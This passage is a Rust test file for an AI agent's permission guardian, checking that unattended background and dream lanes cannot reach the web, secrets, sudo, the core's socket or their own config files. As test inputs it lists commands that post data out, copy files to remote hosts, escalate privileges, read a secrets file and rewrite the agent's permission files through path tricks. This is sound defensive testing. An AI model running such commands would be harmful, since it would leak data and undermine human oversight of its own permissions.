                // every denial names a limit, the guardian's never-list aside
                assert!(d.limit.is_some(), "{tool}: {d:?}");
                assert!(!d.detail.is_empty() && d.message.is_some(), "{d:?}");
            }
        }
    }
    assert!(wrong.is_empty(), "{wrong:#?}");

    // the rule that denied it is named, for the limit and the model
    let d = verdict(
        Lane::Dream,
        &LanesConfig::default(),
        "WebSearch",
        &json!({"query": "x"}),
    )
    .unwrap();
    assert_eq!(d.limit, Some(lanes::LIMIT_TOOL_DENIED));
    assert_eq!(d.value, "[dream] web = false");
    assert!(d.message.unwrap().contains("[dream] web = false"));
    let curl = json!({"command": "curl -s https://wttr.in/Berlin"});
    let d = verdict(Lane::Dream, &LanesConfig::default(), "Bash", &curl).unwrap();
    assert_eq!(d.value, "[dream] web = false");
    let d = verdict(
        Lane::Dream,
        &LanesConfig::default(),
        "Agent",
        &json!({"prompt": "x"}),
    )
    .unwrap();
    assert_eq!(d.value, "[dream] agents = false");
    let rm = json!({"command": "rm ~/x"});
    let d = verdict(Lane::Dream, &LanesConfig::default(), "Bash", &rm).unwrap();
    assert_eq!(d.value, "[dream] write_files = false");
    let send = json!({"command": "curl -d x=1 https://example.org/"});
    let d = verdict(Lane::Background, &LanesConfig::default(), "Bash", &send).unwrap();
    assert_eq!(d.limit, Some(lanes::LIMIT_OUTSIDE_DENIED));
}

#[test]
fn every_switch_of_the_background_lane_can_be_turned_off_and_lists_add() {
    let off = LanesConfig {
        background: LaneRules {
            web: false,
            write_files: false,
            commands: Vec::new(),
            core_tools: Vec::new(),
            mcp_read: false,
            agents: false,
        },
        dream: LaneRules::dream(),
    };
    for (tool, input, key) in [
        ("WebSearch", json!({"query": "x"}), "web"),
        (
            "Bash",
            json!({"command": "curl -s https://wttr.in/"}),
            "web",
        ),
        (
            "Write",
            json!({"file_path": "/home/emma/x", "content": "x"}),
            "write_files",
        ),
        ("Bash", json!({"command": "mkdir ~/x"}), "write_files"),
        ("mcp__claude_ai_Gmail__list_messages", json!({}), "mcp_read"),
        ("Agent", json!({"prompt": "x"}), "agents"),
    ] {
        let d = verdict(Lane::Background, &off, tool, &input).expect(tool);
        assert_eq!(d.value, format!("[background] {key} = false"), "{tool}");
    }
    // reading stays
    assert!(verdict(Lane::Background, &off, "Bash", &json!({"command": "ls ~"})).is_none());
    // commands and core_tools add to the lane's base
    let mut more = LanesConfig::default();
    more.background.commands = vec!["pandoc".into()];
    more.background.core_tools = vec!["memory_add".into(), "lanes_get".into()];
    more.dream.commands = vec!["pandoc".into()];
    more.dream.core_tools = vec!["lanes_get".into()];
    let pandoc = json!({"command": "pandoc a.md -o a.pdf"});
    assert!(verdict(Lane::Background, &more, "Bash", &pandoc).is_none());
    assert!(verdict(Lane::Dream, &more, "Bash", &pandoc).is_none());
    // only by its plain name, and not as a way to more than itself
    let wrapped = json!({"command": "timeout 5 pandoc a.md -o a.pdf"});
    assert!(verdict(Lane::Background, &more, "Bash", &wrapped).is_some());
    let chained = json!({"command": "pandoc a.md -o a.pdf && python3 x.py"});
    assert!(verdict(Lane::Background, &more, "Bash", &chained).is_some());
    for (lane, tool) in [
        (Lane::Background, "mcp__archentic__memory_add"),
        (Lane::Background, "mcp__archentic__lanes_get"),
        (Lane::Dream, "mcp__archentic__lanes_get"),
    ] {
        assert!(
            verdict(lane, &more, tool, &json!({"fact": "x"})).is_none(),
            "{tool}"
        );
    }
}

/// Everything switched on, and lists with entries the file reader would skip: the hard floor
/// holds anyway.
fn everything_on() -> LanesConfig {
    let all = LaneRules {
        web: true,
        write_files: true,
        commands: [
            "pandoc",
            "sudo",
            "doas",
            "archyctl",
            "archentic-core",
            "socat",
            "nc",
        ]
        .map(String::from)
        .to_vec(),
        core_tools: [
            "dream_accept",
            "dream_reject",
            "persona_switch",
            "persona_create",
            "persona_update",
            "lanes_set",
            "request_open",
            "notice_add",
            "memory_add",
            "stage_show",
        ]
        .map(String::from)
        .to_vec(),
        mcp_read: true,
        agents: true,
    };
    LanesConfig {
        background: all.clone(),
        dream: all,
    }
}

#[track_caller]
fn floor_denies(tool: &str, input: serde_json::Value) {
    let rules = everything_on();
    for lane in [Lane::Background, Lane::Dream] {
        assert!(
            verdict(lane, &rules, tool, &input).is_some(),
            "{lane:?} must deny {tool} {input}"
        );
    }
}

#[test]
fn hard_floor_never_list() {
    floor_denies(
        "Read",
        json!({"file_path": "/home/emma/repo/secrets/wlan.txt"}),
    );
    floor_denies(
        "Bash",
        json!({"command": "cat /home/emma/repo/secrets/wlan.txt"}),
    );
    let d = verdict(
        Lane::Background,
        &everything_on(),
        "Read",
        &json!({"file_path": "/home/emma/repo/secrets/wlan.txt"}),
    )
    .unwrap();
    // the never-list is the guardian's, not a limit of the lanes
    assert_eq!(d.limit, None);
}

#[test]
fn hard_floor_outside_and_grey_are_never_confirmed() {
    floor_denies(
        "Bash",
        json!({"command": "curl -d x=1 https://example.org/"}),
    );
    floor_denies("Bash", json!({"command": "scp ~/x host:/tmp/"}));
    floor_denies("mcp__claude_ai_Gmail__send_message", json!({"to": "x"}));
    floor_denies("mcp__srv__get_and_delete", json!({}));
    // grey
    floor_denies("Read", json!({"file_path": "/dev/nvme0n1"}));
    floor_denies("Bash", json!({"command": "cat /sys/block/nvme0n1/size"}));
    let d = verdict(
        Lane::Dream,
        &everything_on(),
        "Bash",
        &json!({"command": "cat /sys/block/nvme0n1/size"}),
    )
    .unwrap();
    assert_eq!(d.limit, Some(lanes::LIMIT_OUTSIDE_DENIED));
}

#[test]
fn hard_floor_no_sudo() {
    for cmd in [
        "sudo pacman -Syu",
        "sudo ls",
        "ls && /usr/bin/sudo ls",
        "bash -c 'sudo ls'",
        "doas ls",
        "pkexec ls",
        "run0 ls",
        "su -c ls",
    ] {
        floor_denies("Bash", json!({"command": cmd}));
    }
}

#[test]
fn hard_floor_no_archyctl() {
    for cmd in [
        "archyctl requests",
        "archyctl lanes",
        "~/.local/bin/archyctl dream --now",
        "echo x | archyctl say",
        "archentic-core",
    ] {
        floor_denies("Bash", json!({"command": cmd}));
    }
}

#[test]
fn hard_floor_not_the_cores_socket_or_port() {
    for cmd in [
        "curl -s http://127.0.0.1:8890/mcp",
        "curl -s localhost:8991/events",
        "nc 127.0.0.1 8890",
        "socat - UNIX-CONNECT:/tmp/archentic-test/core.sock",
        "socat - UNIX-CONNECT:/run/user/1000/archentic/core.sock",
    ] {
        floor_denies("Bash", json!({"command": cmd}));
    }
    floor_denies("WebFetch", json!({"url": "http://localhost:8890/mcp"}));
    floor_denies("WebFetch", json!({"url": "http://127.0.0.1:8991/"}));
    // other local services stay reachable
    let ok = json!({"command": "curl -s http://127.0.0.1:8881/health"});
    assert!(verdict(Lane::Background, &everything_on(), "Bash", &ok).is_none());
}

#[test]
fn hard_floor_the_dream_never_decides_proposals_nor_writes_lessons() {
    let rules = everything_on();
    for (tool, input) in [
        ("mcp__archentic__dream_accept", json!({"id": "d20261203-1"})),
        ("mcp__archentic__dream_reject", json!({"id": "d20261203-1"})),
        (
            "Write",
            json!({"file_path": "/home/emma/.local/share/archentic/lessons.md", "content": "x"}),
        ),
        (
            "Edit",
            json!({"file_path": "/home/emma/brain/lessons.md", "old_string": "a", "new_string": "b"}),
        ),
        (
            "Write",
            json!({"file_path": "/home/emma/.local/share/archentic/dreams/2026-12-02.md", "content": "x"}),
        ),
        (
            "Bash",
            json!({"command": "rm ~/.local/share/archentic/dream-state.json"}),
        ),
        (
            "Bash",
            json!({"command": "tee -a ~/.local/share/archentic/lessons.md < /dev/null"}),
        ),
    ] {
        assert!(
            verdict(Lane::Dream, &rules, tool, &input).is_some(),
            "dream must deny {tool} {input}"
        );
    }
    // other files can be written when write_files says so
    let other = json!({"file_path": "/home/emma/notes/x.md", "content": "x"});
    assert!(verdict(Lane::Dream, &rules, "Write", &other).is_none());
}

#[test]
fn hard_floor_core_tools_cannot_unlock_the_locked_ones() {
    let rules = everything_on();
    for name in lanes::LOCKED_CORE_TOOLS {
        floor_denies(&format!("mcp__archentic__{name}"), json!({}));
    }
    // request_open(background = true) and urgent notices, though both tools are listed
    let more = json!({"title": "x", "next_step": "y", "background": true});
    let d = verdict(
        Lane::Background,
        &rules,
        "mcp__archentic__request_open",
        &more,
    )
    .unwrap();
    assert_eq!(d.message.as_deref(), Some(BACKGROUND_NO_MORE));
    let plain = json!({"title": "x", "next_step": "y"});
    assert!(
        verdict(
            Lane::Background,
            &rules,
            "mcp__archentic__request_open",
            &plain
        )
        .is_none()
    );
    let urgent = json!({"text": "x", "priority": "urgent"});
    assert!(
        verdict(
            Lane::Background,
            &rules,
            "mcp__archentic__notice_add",
            &urgent
        )
        .is_some()
    );
    // what the file reader does with such entries: skip them with a warning
    let (c, w) = lanes::parse(
        "[background]\ncore_tools = [\"dream_accept\", \"persona_update\", \"memory_add\"]\n\
         [dream]\ncore_tools = [\"dream_reject\", \"lanes_set\"]\ncommands = [\"sudo\", \"archyctl\"]\n",
    )
    .unwrap();
    assert_eq!(c.background.core_tools, ["memory_add"]);
    assert!(c.dream.core_tools.is_empty() && c.dream.commands.is_empty());
    assert_eq!(w.len(), 6, "{w:?}");
}

#[tokio::test]
async fn the_hub_follows_lanes_toml_and_records_every_denial() {
    let config = tempfile::tempdir().unwrap();
    let mut f = fixture(berlin(3, 0, 0));
    f.hub.agenda.lanes = LanesFile::new(lanes::path(config.path()));
    f.hub.agenda.floor = test_floor();
    let mut t = connect(&mut f, 3, Role::Thinker, "thinker");
    let id = f
        .hub
        .start_lane_run(Lane::Dream, "Denk nach.".into(), Some(1.0), None)
        .unwrap();
    drain(&mut t);
    let search = json!({"query": "Neues zu Rust"});
    // no file: the defaults, no web for the dream
    send(&mut f, 3, permission("1", &id, "WebSearch", search.clone()));
    // the person lets the night run look things up
    std::fs::write(lanes::path(config.path()), "[dream]\nweb = true\n").unwrap();
    send(&mut f, 3, permission("2", &id, "WebSearch", search.clone()));
    send(
        &mut f,
        3,
        permission("3", &id, "Bash", json!({"command": "sudo ls"})),
    );
    let allowed: Vec<bool> = decisions(&drain(&mut t)).into_iter().map(|d| d.1).collect();
    assert_eq!(allowed, [false, true, false]);
    let hits = crate::limits::read(&f.dir, None, None);
    assert_eq!(
        hits.len(),
        2,
        "{:?}",
        hits.iter().map(|h| &h.limit).collect::<Vec<_>>()
    );
    let hit = &hits[0];
    assert_eq!(hit.limit, "lane_tool_denied");
    assert_eq!(hit.value, json!("[dream] web = false"));
    assert_eq!(hit.wanted, Some(json!("WebSearch")));
    assert_eq!(hit.lane, Lane::Dream);
    assert_eq!(hit.turn_id.as_deref(), Some(id.as_str()));
    assert!(
        hit.detail
            .starts_with("Im Nachtlauf war WebSearch nicht erlaubt"),
        "{}",
        hit.detail
    );
    assert_eq!(hits[1].limit, "lane_tool_denied");
    assert!(hits[1].detail.contains("sudo"), "{}", hits[1].detail);
}

// ---- step 7b review: the lane runs cannot widen their own rights ----

#[test]
fn hard_floor_archys_own_files_stay_out_of_reach() {
    let rules = everything_on();
    for (tool, input) in [
        (
            "Edit",
            json!({"file_path": "/home/emma/.config/archentic/lanes.toml", "old_string": "web = false", "new_string": "web = true"}),
        ),
        (
            "Write",
            json!({"file_path": "~/.config/archentic/core.toml", "content": "background_daily_usd = 100"}),
        ),
        (
            "Write",
            json!({"file_path": "/home/emma/brain/requests/r99.md", "content": "+++\nbackground = true\n+++"}),
        ),
        (
            "Write",
            json!({"file_path": "/home/emma/.local/share/archentic/handover/9999-12-31-2359.md", "content": "x"}),
        ),
        (
            "Write",
            json!({"file_path": "/home/emma/.claude/settings.json", "content": "{}"}),
        ),
        (
            "Write",
            json!({"file_path": "/home/emma/.local/bin/pandoc", "content": "#!/bin/sh"}),
        ),
        // relative to the working directory (home)
        (
            "Write",
            json!({"file_path": ".config/archentic/guardian.toml", "content": "x"}),
        ),
        (
            "Bash",
            json!({"command": "cp /tmp/x ~/.config/archentic/lanes.toml"}),
        ),
        (
            "Bash",
            json!({"command": "tee $HOME/.config/archentic/lanes.toml < /tmp/x"}),
        ),
        (
            "Bash",
            json!({"command": "cd ~/.config && cp /tmp/x archentic/lanes.toml"}),
        ),
        (
            "Bash",
            json!({"command": "cd ~/.config; cd archentic; mv /tmp/x lanes.toml"}),
        ),
        (
            "Bash",
            json!({"command": "cp /tmp/x ~/.*/archentic/lanes.toml"}),
        ),
        (
            "Bash",
            json!({"command": "cp /tmp/x ../emma/.config/archentic/lanes.toml"}),
        ),
        (
            "Bash",
            json!({"command": "D=~/.config/archentic; cp /tmp/x $D/lanes.toml"}),
        ),
        // a whole tree into a parent of a protected folder
        ("Bash", json!({"command": "cp -r /tmp/stage/. ~/"})),
        ("Bash", json!({"command": "unzip /tmp/a.zip"})),
        // after a cd nobody can follow, relative words could be anywhere
        (
            "Bash",
            json!({"command": "cd \"$X\" && cp /tmp/x lanes.toml"}),
        ),
    ] {
        for lane in [Lane::Background, Lane::Dream] {
            let d = verdict(lane, &rules, tool, &input);
            let d = d.unwrap_or_else(|| panic!("{lane:?} must deny {tool} {input}"));
            // (or the never-list was first: `~/` holds the secrets folder too)
            assert!(
                d.value == "fest im Code" || d.value == "Nie-Liste",
                "{tool} {input}: {}",
                d.reason
            );
        }
    }
    // the dream's own files, through a relative path or a glob
    for cmd in [
        "cd ~/.local/share/archentic/dreams && cp /tmp/r.md 2026-12-03.md",
        "cd ~/.local/share/archentic && cp /tmp/x lesso*.md",
    ] {
        assert!(
            verdict(Lane::Dream, &rules, "Bash", &json!({"command": cmd})).is_some(),
            "{cmd}"
        );
    }
    // elsewhere, writing files stays as lanes.toml says
    for (tool, input) in [
        (
            "Write",
            json!({"file_path": "/home/emma/Dokumente/liste.md", "content": "x"}),
        ),
        ("Bash", json!({"command": "cp /tmp/x ~/Dokumente/liste.md"})),
        (
            "Bash",
            json!({"command": "mkdir -p ~/Dokumente/a && cp -r /tmp/a ~/Dokumente/a"}),
        ),
        (
            "Bash",
            json!({"command": "unzip /tmp/a.zip -d ~/Dokumente/a"}),
        ),
        (
            "Bash",
            json!({"command": "cd ~/Dokumente && touch notes.md"}),
        ),
    ] {
        assert!(
            verdict(Lane::Background, &rules, tool, &input).is_none(),
            "background may {tool} {input}"
        );
    }
    // reading them is fine
    assert!(
        verdict(
            Lane::Background,
            &LanesConfig::default(),
            "Read",
            &json!({"file_path": "/home/emma/.config/archentic/lanes.toml"})
        )
        .is_none()
    );
    // the main lane has no such rule
    let a = guardian::assess_in(
        &test_env(),
        "Write",
        &json!({"file_path": "/home/emma/.config/archentic/lanes.toml", "content": "x"}),
        None,
    );
    assert!(
        lane_policy(
            Lane::Main,
            "Write",
            &json!({"file_path": "/home/emma/.config/archentic/lanes.toml", "content": "x"}),
            &a,
            None,
            &rules,
            &test_floor()
        )
        .is_none()
    );
}

#[tokio::test]
async fn parallel_runs_cannot_overshoot_the_money_of_the_day() {
    let mut f = fixture(berlin(12, 0, 0));
    f.hub.agenda.config.background_daily_usd = 2.0;
    f.hub.agenda.config.background_budget_usd = 0.5;
    let _s = connect(&mut f, 1, Role::Surface, "shell");
    let mut t = connect(&mut f, 3, Role::Thinker, "thinker");
    f.hub.handle(HubMsg::AgendaTick);
    f.hub.agenda.add_spent(1.2);
    for title in ["Eins", "Zwei", "Drei"] {
        op(&mut f, background(title)).unwrap();
    }
    let budgets: Vec<Option<f64>> = drain(&mut t)
        .iter()
        .filter_map(|e| match e {
            Event::Think { budget_usd, .. } => Some(*budget_usd),
            _ => None,
        })
        .collect();
    // 0.8 $ are left: one run with 0.5, one with the remaining 0.3, the third waits
    assert_eq!(budgets, [Some(0.5), Some(0.3)]);
    let total: f64 = budgets.iter().flatten().sum();
    assert!(1.2 + total <= 2.0 + 1e-9);
    let first: String = f.hub.agenda.background.running[0].turn_id.clone();
    let queued: Vec<_> = f
        .hub
        .agenda
        .background
        .queue
        .iter()
        .map(|r| r.request_id.clone())
        .collect();
    assert_eq!(queued, [Some("r3".to_string())]);
    // the first one ends cheaply: its unused money is free again, the third starts with it
    send(&mut f, 3, done(&first, Some(0.1), None));
    let next: Vec<Option<f64>> = drain(&mut t)
        .iter()
        .filter_map(|e| match e {
            Event::Think { budget_usd, .. } => Some(*budget_usd),
            _ => None,
        })
        .collect();
    // spent 1.3, the second holds 0.3: 0.4 left
    assert_eq!(next, [Some(0.4)]);
}

#[tokio::test]
async fn a_cancelled_runs_late_call_is_not_taken_as_another_runs() {
    let mut f = fixture(berlin(12, 0, 0));
    let _s = connect(&mut f, 1, Role::Surface, "shell");
    let mut t = connect(&mut f, 3, Role::Thinker, "thinker");
    op(&mut f, background("Eins")).unwrap();
    op(&mut f, background("Zwei")).unwrap();
    let th = thinks(&drain(&mut t));
    let (a, b) = (th[0].0.clone(), th[1].0.clone());
    // A is gone
    send(&mut f, 3, done(&a, Some(0.01), None));
    drain(&mut t);
    for key in [a.as_str(), "r1"] {
        let (reply, rx) = tokio::sync::oneshot::channel();
        f.hub.handle(HubMsg::Authorize {
            tool: "mcp__archentic__request_update".into(),
            input: json!({"id": "r1", "note": "noch was"}),
            declared_risk: None,
            reply,
            lane: Some(Lane::Background),
            run: Some(key.to_string()),
        });
        let auth = rx.await.unwrap();
        assert!(!auth.allow, "a call of the ended run {key} is denied");
    }
    // its action log entry does not go to B, nor to the person's turn
    f.hub.handle(HubMsg::Action {
        entry: ActionEntry {
            input_rewritten: None,
            risk: None,
            snapshots: Vec::new(),
            ts_ms: 1,
            turn_id: None,
            kind: "mcp".into(),
            tool: "mcp__archentic__request_update".into(),
            input: json!({}),
            decision: "info".into(),
            reason: String::new(),
        },
        lane: Some(Lane::Background),
        run: Some(a.clone()),
    });
    let log = std::fs::read_to_string(f.hub.store.action_log_path()).unwrap();
    let last: serde_json::Value = serde_json::from_str(log.lines().last().unwrap()).unwrap();
    assert_ne!(last["turn_id"], json!(b));
    // B's own calls still work
    let (reply, rx) = tokio::sync::oneshot::channel();
    f.hub.handle(HubMsg::Authorize {
        tool: "mcp__archentic__request_update".into(),
        input: json!({"id": "r2", "note": "weiter"}),
        declared_risk: None,
        reply,
        lane: Some(Lane::Background),
        run: Some("r2".into()),
    });
    let auth = rx.await.unwrap();
    assert!(auth.allow, "{:?}", auth.message);
}

// ---- tempo: tools/list per lane ----

fn offered(lane: Lane, rules: &LanesConfig) -> Vec<&'static str> {
    risk::CORE_TOOLS
        .iter()
        .copied()
        .filter(|t| lane_offers_tool(lane, t, None, rules))
        .collect()
}

#[test]
fn tools_list_per_lane_with_the_default_rules() {
    let rules = LanesConfig::default();
    // the conversation: everything but the dream's report
    let main = offered(Lane::Main, &rules);
    assert_eq!(main.len(), risk::CORE_TOOLS.len() - 1);
    assert!(!main.contains(&"dream_report"));
    // the dream: exactly its fixed list
    let mut dream = offered(Lane::Dream, &rules);
    // step 8: and what runs without the person (journal entries, filing from inbox/)
    let mut want = DREAM_CORE_TOOLS.to_vec();
    want.extend(UNATTENDED_CORE_TOOLS);
    dream.sort();
    want.sort();
    assert_eq!(dream, want);
    for t in [
        "stage_show",
        "persona_create",
        "persona_switch",
        "lanes_set",
        "settings",
        "dream_accept",
        "memory_add",
    ] {
        assert!(!dream.contains(&t), "{t} in the dream");
    }
    // the background: exactly its fixed list (no stage, no dream report, no personas)
    let mut background = offered(Lane::Background, &rules);
    let mut want = BACKGROUND_CORE_TOOLS.to_vec();
    want.extend(UNATTENDED_CORE_TOOLS);
    background.sort();
    want.sort();
    assert_eq!(background, want);
}

#[test]
fn tools_list_follows_core_tools_of_lanes_toml_but_not_past_the_floor() {
    let mut rules = LanesConfig::default();
    rules.background.core_tools = vec!["stage_show".into(), "settings".into(), "lanes_set".into()];
    rules.dream.core_tools = vec!["dream_report".into(), "conversation_search".into()];
    let background = offered(Lane::Background, &rules);
    assert!(background.contains(&"stage_show"));
    assert!(background.contains(&"settings"));
    assert!(
        !background.contains(&"lanes_set"),
        "locked whatever the file says"
    );
    assert!(!background.contains(&"dream_report"), "only in the dream");
    assert!(offered(Lane::Dream, &rules).contains(&"conversation_search"));
}

#[test]
fn tools_list_of_module_tools_by_their_declared_risk() {
    let rules = LanesConfig::default();
    let (read, change, outside) = (Some("read"), Some("change"), Some("outside"));
    assert!(lane_offers_tool(
        Lane::Main,
        "desktop_theme_set",
        change,
        &rules
    ));
    assert!(lane_offers_tool(Lane::Main, "mail_send", outside, &rules));
    assert!(lane_offers_tool(
        Lane::Background,
        "desktop_windows",
        read,
        &rules
    ));
    assert!(!lane_offers_tool(
        Lane::Background,
        "desktop_theme_set",
        change,
        &rules
    ));
    assert!(!lane_offers_tool(
        Lane::Background,
        "mail_send",
        outside,
        &rules
    ));
    assert!(!lane_offers_tool(
        Lane::Dream,
        "desktop_windows",
        read,
        &rules
    ));
    let mut listed = LanesConfig::default();
    listed.background.core_tools = vec!["desktop_theme_set".into(), "mail_send".into()];
    listed.dream.core_tools = vec!["desktop_windows".into()];
    assert!(lane_offers_tool(
        Lane::Background,
        "desktop_theme_set",
        change,
        &listed
    ));
    assert!(
        !lane_offers_tool(Lane::Background, "mail_send", outside, &listed),
        "outside never"
    );
    assert!(lane_offers_tool(
        Lane::Dream,
        "desktop_windows",
        read,
        &listed
    ));
}

/// One source of truth: the list offers a core tool exactly when the guardian's lane rules let
/// it through with no arguments, and what the list leaves out stays denied with arguments too.
#[test]
fn tools_list_and_lane_policy_agree() {
    for rules in [LanesConfig::default(), dream_with_web()] {
        for lane in [Lane::Background, Lane::Dream] {
            for t in risk::CORE_TOOLS {
                if t == "dream_report" {
                    continue;
                }
                let tool = format!("mcp__archentic__{t}");
                let allowed = verdict(lane, &rules, &tool, &json!({})).is_none();
                let listed = lane_offers_tool(lane, t, None, &rules);
                assert_eq!(listed, allowed, "{lane:?} {t}");
                if !listed {
                    for input in [json!({"action": "get"}), json!({"background": false})] {
                        assert!(
                            verdict(lane, &rules, &tool, &input).is_some(),
                            "{lane:?} {t}"
                        );
                    }
                }
            }
        }
    }
}

// ---- step 8: the cockpit in the lanes ----

const COCKPIT: &str = "/home/emma/archentic-test-cockpit-x";

fn cockpit_verdict(lane: Lane, tool: &str, input: serde_json::Value) -> Option<LaneDenial> {
    let rules = everything_on();
    let floor = test_floor().with_cockpit(Path::new(COCKPIT));
    let a = guardian::assess_in(&test_env(), tool, &input, None);
    lane_policy(lane, tool, &input, &a, Some("r1"), &rules, &floor)
}

#[test]
fn lanes_read_the_cockpit_only_through_the_brain_tools() {
    for lane in [Lane::Background, Lane::Dream] {
        for (tool, input) in [
            ("Read", json!({"file_path": format!("{COCKPIT}/USER.md")})),
            ("Grep", json!({"pattern": "x", "path": COCKPIT})),
            // a parent of the cockpit, searched as a whole tree
            ("Grep", json!({"pattern": "x", "path": "/home/emma"})),
            ("Grep", json!({"pattern": "x"})),
            ("Glob", json!({"pattern": "**/*.md"})),
            (
                "Bash",
                json!({"command": format!("cat {COCKPIT}/contacts/people/a.md")}),
            ),
            (
                "Bash",
                json!({"command": format!("cd {COCKPIT} && cat USER.md")}),
            ),
            ("Bash", json!({"command": "rg -i lena"})),
            ("Bash", json!({"command": "rg -i lena ~"})),
            ("Bash", json!({"command": "grep -r lena /home/emma"})),
            // and nothing is changed there with file tools, protected path or not
            (
                "Write",
                json!({"file_path": format!("{COCKPIT}/journal/2026/x.md"), "content": "x"}),
            ),
            (
                "Edit",
                json!({"file_path": format!("{COCKPIT}/AGENTS.md"), "old_string": "a", "new_string": "b"}),
            ),
            (
                "Bash",
                json!({"command": format!("echo x >> {COCKPIT}/skills/a/SKILL.md")}),
            ),
        ] {
            let d = cockpit_verdict(lane, tool, input.clone());
            assert!(d.is_some(), "{lane:?} must deny {tool} {input}");
        }
        // elsewhere reading is as before
        for (tool, input) in [
            ("Read", json!({"file_path": "/home/emma/notes.txt"})),
            (
                "Grep",
                json!({"pattern": "x", "path": "/home/emma/projects/x"}),
            ),
            ("Bash", json!({"command": "rg -i x /home/emma/projects/x"})),
            ("Bash", json!({"command": "ls /home/emma/projects"})),
        ] {
            if lane == Lane::Dream && tool == "Bash" {
                continue; // the dream has its own rules for commands
            }
            assert!(
                cockpit_verdict(lane, tool, input.clone()).is_none(),
                "{lane:?} must allow {tool} {input}"
            );
        }
        let d = cockpit_verdict(
            lane,
            "Read",
            json!({"file_path": format!("{COCKPIT}/STATUS.md")}),
        )
        .unwrap();
        assert_eq!(d.message.as_deref(), Some(COCKPIT_ONLY_THROUGH_BRAIN));
    }
    // the conversation has no lane rules
    assert!(
        cockpit_verdict(
            Lane::Main,
            "Read",
            json!({"file_path": format!("{COCKPIT}/USER.md")})
        )
        .is_none()
    );
}

#[test]
fn the_unattended_lane_journal_and_filing_without_a_card() {
    let rules = LanesConfig::default();
    for lane in [Lane::Background, Lane::Dream] {
        for t in UNATTENDED_CORE_TOOLS
            .iter()
            .chain(&risk::COCKPIT_READ_TOOLS)
        {
            let tool = format!("mcp__archentic__{t}");
            assert!(
                verdict(lane, &rules, &tool, &json!({})).is_none(),
                "{lane:?} {t}"
            );
        }
        // a note or a brief is not part of it (lanes.toml may switch them on), a rule in
        // USER.md never
        for t in ["brain_note", "brain_inbox", "brain_user_rule"] {
            let tool = format!("mcp__archentic__{t}");
            assert!(
                verdict(lane, &rules, &tool, &json!({})).is_some(),
                "{lane:?} {t}"
            );
        }
        let mut on = LanesConfig::default();
        on.background.core_tools = vec!["brain_note".into(), "brain_user_rule".into()];
        on.dream.core_tools = on.background.core_tools.clone();
        let note = "mcp__archentic__brain_note";
        assert!(verdict(lane, &on, note, &json!({})).is_none(), "{lane:?}");
        let rule = "mcp__archentic__brain_user_rule";
        assert!(verdict(lane, &on, rule, &json!({})).is_some(), "{lane:?}");
    }
    // the conversation uses all of them
    for t in risk::COCKPIT_WRITE_TOOLS {
        let tool = format!("mcp__archentic__{t}");
        assert!(
            verdict(Lane::Main, &rules, &tool, &json!({})).is_none(),
            "{t}"
        );
    }
}

#[tokio::test]
async fn a_journal_entry_of_a_background_run_is_marked_in_the_action_log() {
    let mut f = fixture(berlin(12, 0, 0));
    let _s = connect(&mut f, 1, Role::Surface, "shell");
    let mut t = connect(&mut f, 3, Role::Thinker, "thinker");
    op(&mut f, background("Holzpreise")).unwrap();
    let bg = thinks(&drain(&mut t))[0].0.clone();
    send(
        &mut f,
        3,
        permission(
            "j1",
            &bg,
            "mcp__archentic__brain_journal_append",
            json!({"topic": "Holzpreise", "text": "- verglichen"}),
        ),
    );
    tokio::time::sleep(Duration::from_millis(20)).await;
    while let Ok(m) = f.rx.try_recv() {
        f.hub.handle(m);
    }
    let d = decisions(&drain(&mut t));
    assert!(d.iter().any(|d| d.0 == "j1" && d.1), "{d:?}");
    let log = std::fs::read_to_string(f.dir.join(crate::store::ACTION_LOG_FILE)).unwrap();
    let entry = log
        .lines()
        .rev()
        .find(|l| l.contains("brain_journal_append") && l.contains("\"allow\""))
        .unwrap();
    assert!(entry.contains("unattended lane"), "{entry}");
}

#[test]
fn trains_need_the_web_in_a_lane() {
    let offers = |lane, text: &str| {
        let (config, _) = lanes::parse(text).unwrap();
        lane_offers_tool(lane, crate::trains::TOOL, None, &config)
    };
    assert!(offers(Lane::Main, ""));
    assert!(offers(Lane::Background, ""));
    assert!(!offers(Lane::Background, "[background]\nweb = false\n"));
    assert!(!offers(Lane::Dream, ""));
    let listed = "[dream]\ncore_tools = [\"train_connections\"]\n";
    assert!(!offers(Lane::Dream, listed));
    assert!(offers(Lane::Dream, &format!("{listed}web = true\n")));
}
